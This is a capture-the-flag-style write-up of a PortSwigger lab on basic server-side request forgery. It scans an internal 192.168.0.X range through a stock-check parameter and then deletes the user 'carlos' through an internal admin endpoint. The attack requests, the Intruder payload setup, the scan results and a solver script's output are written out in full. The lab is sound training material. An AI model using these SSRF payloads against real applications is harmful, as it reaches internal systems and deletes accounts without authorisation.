# Lab: Basic SSRF against another back-end system

### Instructions

This lab has a stock check feature which fetches data from an internal system.

To solve the lab, use the stock check functionality to scan the internal `192.168.0.X` range for an admin interface on port `8080`, then use it to delete the user `carlos`. 

### Solution

Clicking on a product in the shop we see there is a "Check stock" feature.

Inspecting this in Burp we find:

```
POST /product/stock HTTP/2
Host: 0a880000038b5b0680ca9a7c001600bb.web-security-academy.net
Cookie: session=7UN0dHELfR86x9OKmgZpOMhTCSYzbVmt
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: https://0a880000038b5b0680ca9a7c001600bb.web-security-academy.net/product?productId=1
Content-Type: application/x-www-form-urlencoded
Content-Length: 96
Origin: https://0a880000038b5b0680ca9a7c001600bb.web-security-academy.net
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0
Te: trailers

stockApi=http%3A%2F%2F192.168.0.1%3A8080%2Fproduct%2Fstock%2Fcheck%3FproductId%3D1%26storeId%3D1
```

We see here `stockApi` is querying 192.168.0.1 for a product check.

The goal of this lab is to discover another internal system we can access via SSRF on port 8080.

Let's send the request to Intruder for testing.

We can update the `stockApi` field to:

```
stockApi=http://192.168.0.§1§:8080/admin
```

And then in the payloads section select numbers from 1-255.

We can launch the attack which will test each iteration looking for the internal host.

We can filter the scan by status code, which returns a 200 at the internal host:

```
171	171	200	336	false	false	3378	
0		400	340	false	false	141	
1	1	400	284	false	false	141	
2	2	500	341	false	false	2581	
3	3	500	337	false	false	2581	
```

We can send this request to repeater and update `stockApi` to:

```
stockApi=http://192.168.0.171:8080/admin/delete?username=carlos
```

Sending this request marks the lab as solved.

### Python Solution

See `ssrf_02.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Server-Side_Request_Forgery/SSRF_02_basic_ssrf_against_another_back-end_system]
└─$ python ssrf_02.py https://0a880000038b5b0680ca9a7c001600bb.web-security-academy.net/
[*] Trying host: 192.168.0.171       
[+] Found internal host at: http://192.168.0.171:8080/admin
[*] Performing SSRF to delete user carlos via http://192.168.0.171:8080/admin/delete?username=carlos
[+] Lab solved!
```